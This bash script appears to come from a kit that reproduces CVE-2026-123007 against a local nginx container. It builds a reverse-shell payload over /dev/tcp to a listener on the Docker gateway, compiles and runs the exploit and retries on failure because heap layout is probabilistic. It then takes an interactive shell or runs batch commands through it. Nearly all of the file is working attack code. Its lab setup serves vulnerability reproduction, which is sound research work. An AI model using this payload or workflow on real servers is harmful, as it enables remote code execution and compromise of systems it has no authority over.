#!/bin/bash
# 拿到 TTY shell（官方默认降权形态；自动重试 + PTY 升级）
# 用法: 30-get-shell.sh ["cmd1;cmd2"]      交互模式 = 不带参数
set -uo pipefail
KIT=$(cd "$(dirname "$0")/.." && pwd)
EX="$KIT/third_party/CVE-2026-123007"
CMDS=${1:-}
LPORT=${LPORT:-4488}
TRIES=${TRIES:-4}
PORT=${PORT:-19445}
NAME=${NAME:-rapid7-nginx-h2-default}
PROFILE=${PROFILE:-golden-nginx-1.31.8-debian13-amd64}

[ -d "$EX" ] || { echo "!! 先执行 scripts/05-fetch-exploit.sh"; exit 1; }
[ -x "$EX/exploit/streamer" ] || cc -O2 -Wall -Wextra -Werror "$EX/exploit/streamer.c" -lcrypto -o "$EX/exploit/streamer"
[ -x "$KIT/.venv/bin/python" ] || { echo "!! 先执行一次 scripts/20-exploit.sh 完成 venv 初始化"; exit 1; }

GW=$(docker network inspect bridge --format '{{range .IPAM.Config}}{{.Gateway}}{{end}}')
PAYLOAD="bash -c 'bash -i >& /dev/tcp/$GW/$LPORT 0>&1'"
echo "[*] 形态=官方默认(user nginx) | 目标 127.0.0.1:$PORT | 回连 $GW:$LPORT | 载荷 ${#PAYLOAD}B"
[ ${#PAYLOAD} -le 120 ] || { echo "!! 载荷超长"; exit 1; }

for i in $(seq 1 "$TRIES"); do
  echo; echo "===== 尝试 $i/$TRIES ====="
  pkill -f "[n]ginx_shell\.py" 2>/dev/null; sleep 1
  VERIFY=0 bash "$KIT/scripts/10-setup-target.sh" >/dev/null 2>&1 || { echo "!! 靶标部署失败"; exit 1; }

  if [ -n "$CMDS" ]; then
    LOG="$KIT/evidence/shell-batch.log"; : > "$LOG"
    python3 "$KIT/tools/nginx_shell.py" -p "$LPORT" -b "$GW" --cmds "$CMDS" >> "$LOG" 2>&1 &
    LSN=$!; sleep 1.5
    ( cd "$EX" && timeout 900 "$KIT/.venv/bin/python" exploit/exploit.py \
        --target "https://127.0.0.1:$PORT/" --profile "$PROFILE" --cmd "$PAYLOAD" \
        > "$KIT/evidence/exploit-run.log" 2>&1 )
    wait $LSN 2>/dev/null
    tail -3 "$KIT/evidence/exploit-run.log"
    if grep -q "SHELL 回连" "$LOG" 2>/dev/null; then
      echo "===== 成功（尝试 $i） ====="; cat "$LOG"; exit 0
    fi
  else
    ( cd "$EX" && timeout 900 "$KIT/.venv/bin/python" exploit/exploit.py \
        --target "https://127.0.0.1:$PORT/" --profile "$PROFILE" --cmd "$PAYLOAD" \
        > "$KIT/evidence/exploit-run.log" 2>&1 ) &
    sleep 1
    echo "[*] 监听中（约 110 秒后回连）..."
    if python3 "$KIT/tools/nginx_shell.py" -p "$LPORT" -b "$GW"; then exit 0; fi
  fi
  echo "[!] 本次未命中（堆布局概率性），重试"
done
echo "[!] $TRIES 次均失败，见 docs/03-troubleshooting.md"
exit 1
